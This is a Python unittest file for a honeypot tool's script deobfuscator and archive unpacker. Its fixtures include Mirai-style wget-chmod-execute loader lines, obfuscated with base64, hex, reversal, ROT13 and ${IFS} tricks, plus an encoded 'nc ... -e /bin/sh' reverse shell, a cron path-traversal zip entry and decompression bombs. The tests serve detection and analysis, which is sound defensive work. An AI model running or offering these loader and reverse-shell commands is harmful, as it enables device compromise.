# SPDX-License-Identifier: GPL-2.0-or-later
# Copyright (C) 2026 The LanPulse authors
"""Shell-script deobfuscation and archive unpacking. Nothing here runs captured data: scripts are rewritten as text
and archives are opened in memory."""
import base64
import bz2
import gzip
import io
import lzma
import pathlib
import struct
import sys
import tarfile
import tempfile
import time
import types
import unittest
import zipfile

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent.parent))

import archivelook
import honeyanalysis as ha
import scriptlook

ELF = b"\x7fELF\x01\x01\x01" + b"\0" * 9 + struct.pack("<HHIIIIIHHHHHH", 2, 40, 1, 0x8000, 0, 0, 0, 52, 32, 0, 40, 0, 0) \
    + b"\0" * 64 + b"/dev/watchdog TSource Engine Query 203.0.113.99"


def b64(data: bytes) -> str:
    return base64.b64encode(data).decode()


def mkzip(files, method=zipfile.ZIP_DEFLATED) -> bytes:
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", method) as z:
        for name, data in files:
            z.writestr(name, data)
    return b.getvalue()


def mktar(files, mode="w") -> bytes:
    b = io.BytesIO()
    with tarfile.open(fileobj=b, mode=mode) as t:
        for name, data in files:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            t.addfile(info, io.BytesIO(data))
    return b.getvalue()


class Deobfuscate(unittest.TestCase):
    def run_it(self, script):
        return scriptlook.deobfuscate(script)

    def test_joined_variables_and_arch_loop(self):
        r = self.run_it("a=ht; b=tp; H=198.51.100.23\nu=$a$b://$H/bins\n"
                        "for x in arm7 mips mpsl x86_64; do wget $u/sora.$x -O /tmp/.s; chmod +x /tmp/.s; /tmp/.s; done\n")
        urls = [d["url"] for d in r["downloads"]]
        self.assertEqual(urls, ["http://198.51.100.23/bins/sora." + a for a in ("arm7", "mips", "mpsl", "x86_64")])
        self.assertEqual([d["arch"] for d in r["downloads"]], ["ARMv7", "MIPS", "MIPS little-endian", "x86-64"])
        self.assertEqual({d["saved_as"] for d in r["downloads"]}, {"/tmp/.s"})
        hows = {t["how"] for t in r["techniques"]}
        self.assertIn("variables joined", hows)
        self.assertIn("loop written out for each value", hows)
        self.assertEqual([b["name"] for b in r["arch_binaries"]][:4], ["sora.arm7", "sora.mips", "sora.mpsl", "sora.x86_64"])

    def test_multi_line_loop_over_a_variable_list(self):
        r = self.run_it("ARCHS='arm mips'\nfor a in $ARCHS\ndo\n  busybox wget http://192.0.2.10/b.$a\ndone\necho end\n")
        self.assertEqual([d["url"] for d in r["downloads"]], ["http://192.0.2.10/b.arm", "http://192.0.2.10/b.mips"])
        self.assertIn("echo end", r["text"])

    def test_base64_eval_hex_reverse_rot13_and_escapes(self):
        inner = "wget http://203.0.113.50/x.arm7"
        script = "\n".join([
            'eval "$(echo %s | base64 -d)"' % b64(inner.encode()),
            "echo %s | base64 --decode | sh" % b64(b"curl -o k http://203.0.113.51/k.mips"),
            "echo %s | xxd -r -p | bash" % b"tftp -g -r t.ppc 203.0.113.52".hex(),
            "echo 'cpsm.r/35.311.0.302//:ptth tegw' | rev | sh",
            "echo 'jtrg uggc://203.0.113.54/e.fu' | tr 'A-Za-z' 'N-ZA-Mn-za-m' | sh",
            r"$'\x77\x67\x65\x74' http://203.0.113.55/e.x86",
            r"printf '\167\147\145\164 http://203.0.113.56/o.sh' | sh",
            "w'g'e\"t\" http://203.0.113.57/q.sh",
            "cd${IFS}/tmp;wget${IFS}http://203.0.113.58/i.sh",
            "w$@get http://203.0.113.59/at.sh",
            r"\w\g\e\t http://203.0.113.60/bs.sh",
        ])
        r = self.run_it(script)
        urls = {d["url"] for d in r["downloads"]}
        for want in ("http://203.0.113.50/x.arm7", "http://203.0.113.51/k.mips", "tftp://203.0.113.52/t.ppc",
                     "http://203.0.113.53/r.mspc", "http://203.0.113.54/r.sh", "http://203.0.113.55/e.x86",
                     "http://203.0.113.56/o.sh", "http://203.0.113.57/q.sh", "http://203.0.113.58/i.sh",
                     "http://203.0.113.59/at.sh", "http://203.0.113.60/bs.sh"):
            self.assertIn(want, urls)
        hows = {t["how"] for t in r["techniques"]}
        for want in ("base64 then run", "hex then run", "reversed text then run", "ROT13 then run",
                     "escaped characters", "quotes inside words", "${IFS} used as a space",
                     "empty values inserted into words", "backslashes inside command names"):
            self.assertIn(want, hows)
        self.assertNotIn("eval", r["text"].split("\n")[0])

    def test_nested_layers_are_followed(self):
        layer2 = "wget http://198.51.100.77/deep.sh"
        layer1 = "echo %s | base64 -d | sh" % b64(layer2.encode())
        r = self.run_it("echo %s | base64 -d | sh" % b64(layer1.encode()))
        self.assertEqual([d["url"] for d in r["downloads"]], ["http://198.51.100.77/deep.sh"])
        self.assertGreaterEqual(r["passes"], 2)

    def test_binary_base64_is_described_not_inlined(self):
        r = self.run_it("echo %s | base64 -d > /tmp/x" % b64(ELF))
        self.assertNotIn("echo %s" % b64(ELF)[:20], r["text"])
        self.assertIn("base64-encoded Linux program", r["text"])

    def test_tftp_ftpget_and_dev_tcp_downloads(self):
        r = self.run_it("tftp 192.0.2.5 -c get mips.bin\nftpget -v -u a -p a -P 2121 192.0.2.6 loc.arm rem.arm\n"
                        "exec 3<>/dev/tcp/192.0.2.7/8080; echo -e 'GET /p.x86 HTTP/1.0\\r\n' >&3\n"
                        "wget 192.0.2.8/noscheme.sh\n")
        self.assertEqual([d["url"] for d in r["downloads"]],
                         ["tftp://192.0.2.5/mips.bin", "ftp://192.0.2.6:2121/rem.arm", "http://192.0.2.7:8080/p.x86",
                          "http://192.0.2.8/noscheme.sh"])

    def test_bare_two_label_domain_downloads(self):
        r = self.run_it("wget example.com/payload\nwget sub.example.com/payload\n"
                        "wget 198.51.100.5/payload\nwget https://example.com/explicit\n")
        self.assertEqual([d["url"] for d in r["downloads"]], [
            "http://example.com/payload", "http://sub.example.com/payload",
            "http://198.51.100.5/payload", "https://example.com/explicit",
        ])

    def test_command_substitution_is_left_alone(self):
        r = self.run_it("X=$(uname -m)\nwget http://192.0.2.9/b.$X\n")
        self.assertIn("$X", r["text"])
        self.assertFalse(any(d["arch"] for d in r["downloads"]))

    def test_plain_script_is_unchanged_and_hostile_input_is_bounded(self):
        r = self.run_it("#!/bin/sh\necho hello\n")
        self.assertFalse(r["changed"])
        for evil in ("$a" * 200_000, "a=$a$a\n" * 30_000, "for x in a b c; do\n" * 5000, "'" * 300_000,
                     "${IFS}" * 60_000, "\\x41" * 100_000, "x=" + "y" * 400_000):
            t = time.monotonic()
            out = scriptlook.deobfuscate(evil)
            self.assertLess(time.monotonic() - t, 15, evil[:20])
            self.assertLessEqual(len(out["text"]), scriptlook.MAX_OUTPUT)


class Unpack(unittest.TestCase):
    def test_formats_and_nesting(self):
        sh = b"#!/bin/sh\nwget http://203.0.113.5/x.arm7\n"
        tgz = mktar([("bins/x.sh", sh), ("bins/x.arm7", ELF)], "w:gz")
        z = mkzip([("../../etc/cron.d/evil.sh", sh), ("nested.tar.gz", tgz)])
        r = archivelook.unpack(z)
        self.assertEqual(r["format"], "zip")
        self.assertEqual([p for p, _ in r["files"]],
                         ["../../etc/cron.d/evil.sh", "nested.tar.gz/bins/x.sh", "nested.tar.gz/bins/x.arm7"])
        self.assertEqual(dict(r["files"])["nested.tar.gz/bins/x.arm7"], ELF)
        for data, fmt in ((bz2.compress(sh), "bzip2"), (lzma.compress(mktar([("q", sh)])), "xz"),
                          (gzip.compress(sh), "gzip"), (mktar([("t", sh)]), "tar")):
            r = archivelook.unpack(data)
            self.assertEqual((r["format"], [d for _, d in r["files"]]), (fmt, [sh]))

    def test_truncated_compressed_streams_are_analysed_as_partial(self):
        payload = b"#!/bin/sh\nwget http://192.0.2.9/x.mips\n" + b"echo filler\n" * 400
        for packed in (gzip.compress(payload), bz2.compress(payload), lzma.compress(payload)):
            with self.subTest(format=archivelook.kind(packed)):
                result = archivelook.unpack(packed[:len(packed) * 2 // 3])
                self.assertTrue(any("incomplete" in note for note in result["notes"]))
                if archivelook.kind(packed) == "bzip2":
                    # bzip2 works in whole blocks: a cut inside the only block leaves nothing to show.
                    self.assertEqual(result["files"], [])
                    continue
                self.assertEqual(len(result["files"]), 1)
                got = result["files"][0][1]
                self.assertTrue(payload.startswith(got) and 0 < len(got) < len(payload) + 1)
                self.assertTrue(result["members"][0]["partial"])
                self.assertTrue(result["members"][0]["truncated"])
                self.assertIn("Partial", result["members"][0]["note"])
                self.assertTrue(any("incomplete" in note for note in result["notes"]))

    def test_cut_off_trailer_still_gives_the_whole_payload_marked_partial(self):
        payload = b"#!/bin/sh\necho almost complete\n"
        for packed in (gzip.compress(payload), bz2.compress(payload), lzma.compress(payload)):
            with self.subTest(format=archivelook.kind(packed)):
                result = archivelook.unpack(packed[:-4])
                if result["files"]:
                    self.assertTrue(payload.startswith(result["files"][0][1]))
                    self.assertTrue(result["members"][0]["partial"])
                self.assertTrue(any("incomplete" in note for note in result["notes"]))

    def test_trailing_garbage_keeps_the_unpacked_part(self):
        payload = b"#!/bin/sh\necho appended\n"
        for packed in (gzip.compress(payload), bz2.compress(payload), lzma.compress(payload)):
            with self.subTest(format=archivelook.kind(packed)):
                result = archivelook.unpack(packed + b"NOT-A-STREAM" * 3)
                self.assertEqual([d for _, d in result["files"]], [payload])
                self.assertTrue(result["members"][0]["partial"])
                self.assertTrue(any("trailing data" in note for note in result["notes"]))

    def test_gzip_zero_padding_is_not_partial(self):
        payload = b"#!/bin/sh\necho padded\n"
        result = archivelook.unpack(gzip.compress(payload) + b"\0" * 512)
        self.assertEqual([d for _, d in result["files"]], [payload])
        self.assertFalse(result["members"][0]["partial"])

    def test_header_only_stream_gives_nothing(self):
        result = archivelook.unpack(gzip.compress(b"x" * 1000)[:10])
        self.assertEqual(result["files"], [])
        self.assertTrue(result["notes"])

    def test_concatenated_compressed_members_are_all_unpacked(self):
        first, second = b"first member\n", b"second member\n"
        for pack, name in ((gzip.compress, "(gunzipped)"), (bz2.compress, "(bunzipped)"),
                           (lzma.compress, "(unxz)")):
            with self.subTest(member=name):
                result = archivelook.unpack(pack(first) + pack(second))
                self.assertEqual(result["files"], [(name, first + second)])

    def test_bombs_are_bounded(self):
        t = time.monotonic()
        r = archivelook.unpack(gzip.compress(b"\0" * 200_000_000))
        self.assertTrue(r["bomb"])
        self.assertEqual(r["total"], archivelook.MAX_MEMBER)
        big = mkzip([(f"f{i}", b"\0" * 30_000_000) for i in range(5)])
        r = archivelook.unpack(big)
        self.assertTrue(r["bomb"])
        self.assertLessEqual(r["total"], archivelook.MAX_TOTAL)
        self.assertLess(time.monotonic() - t, 30)

    def test_overlapping_zip_entries_are_a_bomb(self):
        z = bytearray(mkzip([("a", b"\0" * 100_000)]))
        # a second central-directory entry pointing at the same local header (the "overlapping files" bomb)
        cd = z.index(b"PK\x01\x02")
        eocd = z.index(b"PK\x05\x06")
        entry = bytes(z[cd:eocd])
        entry2 = entry.replace(b"a", b"b", 1) if entry.endswith(b"a") else entry[:-1] + b"b"
        new = bytes(z[:eocd]) + entry2
        end = bytearray(z[eocd:])
        struct.pack_into("<HHI", end, 8, 2, 2, len(entry) * 2)
        r = archivelook.unpack(new + bytes(end))
        self.assertTrue(r["bomb"])

    def test_depth_limit_encryption_and_garbage(self):
        d = b"echo hi\n"
        for i in range(6):
            d = mkzip([(f"l{i}", d)])
        r = archivelook.unpack(d)
        self.assertIn("nested deeper", " ".join(m["note"] for m in r["members"]))
        z = bytearray(mkzip([("secret", b"x" * 50)], zipfile.ZIP_STORED))
        z[6] |= 1                                          # mark the local header encrypted
        cd = z.index(b"PK\x01\x02")
        z[cd + 8] |= 1
        r = archivelook.unpack(bytes(z))
        self.assertIn("Password-protected", r["members"][0]["note"])
        self.assertIn("could not be read", archivelook.unpack(b"PK\x03\x04garbage")["notes"][0])


class FakeHp:
    cfg = {}

    def record(self, *a, **k):
        pass

    def _geo(self, ip):
        return {}


class InTheViews(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.auto = []
        nm = types.SimpleNamespace(args=types.SimpleNamespace(demo=False), data_dir=pathlib.Path(self.tmp.name),
                                   notify_plain=lambda *a: None,
                                   ghidra=types.SimpleNamespace(maybe_auto=lambda sha, kind: self.auto.append((sha, kind)),
                                                                evidence=lambda sha: None))
        self.h = ha.HoneyAnalysis(nm, FakeHp())

    def tearDown(self):
        self.tmp.cleanup()

    def test_obfuscated_script_feeds_iocs_score_and_c2(self):
        script = ("#!/bin/sh\na=ht;b=tp\nfor x in arm mips x86; do cd /tmp; wget $a$b://198.51.100.40/m.$x; done\n"
                  'eval "$(echo %s | base64 -d)"\n' % b64(b"iptables -F; nc 45.142.0.41 4444 -e /bin/sh")).encode()
        ok, sha = self.h.add_sample(script, {"ip": "192.0.2.1"}, quiet=True)
        s = self.h.sample(sha)
        self.assertEqual(len(s["deobfuscation"]["downloads"]), 3)
        self.assertIn("http://198.51.100.40/m.arm", [u["value"] for u in s["iocs"]["urls"]])
        self.assertIn("45.142.0.41", [u["value"] for u in s["iocs"]["ips"]])
        self.assertIn("m.mips (MIPS)", s["iocs"]["payload_names"])
        labels = [e["label"] for e in s["score_evidence"]]
        self.assertIn("Obfuscated script", labels)
        self.assertIn("Multi-architecture loader", labels)
        self.assertTrue(any(b.get("deobfuscated") for b in s["script_analysis"]["behaviors"]))
        c2 = {c["value"] for c in self.h.c2_intelligence()["candidates"]}
        self.assertIn("http://198.51.100.40/m.arm", c2)

    def test_archive_members_become_samples_with_links_both_ways(self):
        sh = b"#!/bin/sh\nwget http://203.0.113.5/x.arm7 -O x; chmod +x x; ./x\n"
        z = mkzip([("drop/x.sh", sh), ("drop/x.arm7", ELF), ("drop/again.zip", mkzip([("x.arm7", ELF)]))])
        ok, sha = self.h.add_sample(z, {"ip": "192.0.2.2", "name": "drop.zip"}, quiet=True)
        s = self.h.sample(sha)
        self.assertEqual(s["kind"], "archive")
        paths = {m["path"]: m for m in s["archive"]["members"]}
        self.assertTrue(paths["drop/x.arm7"]["in_store"])
        self.assertEqual(paths["drop/x.arm7"]["kind"], "elf")
        self.assertIn("Mirai-style IoT botnet", s["families"])
        self.assertIn("http://203.0.113.5/x.arm7", [u["value"] for u in s["iocs"]["urls"]])
        self.assertGreaterEqual(s["score"], 40)
        child = self.h.sample(paths["drop/x.arm7"]["sha256"])
        self.assertEqual({p["path"] for p in child["from_archives"]}, {"drop/x.arm7", "drop/again.zip/x.arm7"})
        self.assertTrue(all(p["in_store"] and p["sha256"] == sha for p in child["from_archives"]))
        self.assertIn("drop/x.arm7 (inside drop.zip)", child["names"])
        self.assertIn((child["sha256"], "elf"), self.auto)  # Ghidra's automatic analysis sees the unpacked program
        ev = self.h.sample_evidence(sha, scan_yara=False)
        self.assertEqual(ev["archive_members"][0]["kind"], "elf")
        self.assertEqual(self.h.sample_evidence(child["sha256"], scan_yara=False)["came_from"][0]["type"], "ZIP archive")
        self.h.sample(child["sha256"])                       # reopening rebuilds the analysis but keeps the link
        self.assertTrue(self.h.sample(child["sha256"])["from_archives"])

    def test_program_decoded_from_a_script_becomes_a_sample(self):
        script = ("#!/bin/sh\necho %s | base64 -d > /tmp/.b; chmod +x /tmp/.b; /tmp/.b\n" % b64(ELF)).encode()
        ok, sha = self.h.add_sample(script, {}, quiet=True)
        child = self.h.sample(__import__("hashlib").sha256(ELF).hexdigest())
        self.assertEqual(child["kind"], "elf")
        self.assertEqual(child["from_archives"][0]["sha256"], sha)

    def test_bomb_is_flagged_and_self_containing_archive_does_not_loop(self):
        ok, sha = self.h.add_sample(gzip.compress(b"\0" * 100_000_000), {}, quiet=True)
        s = self.h.sample(sha)
        self.assertTrue(s["archive"]["bomb"])
        self.assertIn("Decompression bomb", [e["label"] for e in s["score_evidence"]])

    def test_session_commands_are_deobfuscated(self):
        cmds = ["cd /tmp", "a=198.51.100.88; wget http://$a/s.arm7", "w'g'et http://198.51.100.89/t.sh"]
        self.h.add_session({"session": "ob1", "ip": "198.51.100.7", "commands": cmds}, quiet=True)
        s = self.h.session("ob1")
        self.assertIn("http://198.51.100.88/s.arm7", [d["url"] for d in s["deobfuscation"]["downloads"]])
        self.assertIn("http://198.51.100.88/s.arm7", {c["value"] for c in self.h.c2_intelligence()["candidates"]})


if __name__ == "__main__":
    unittest.main()
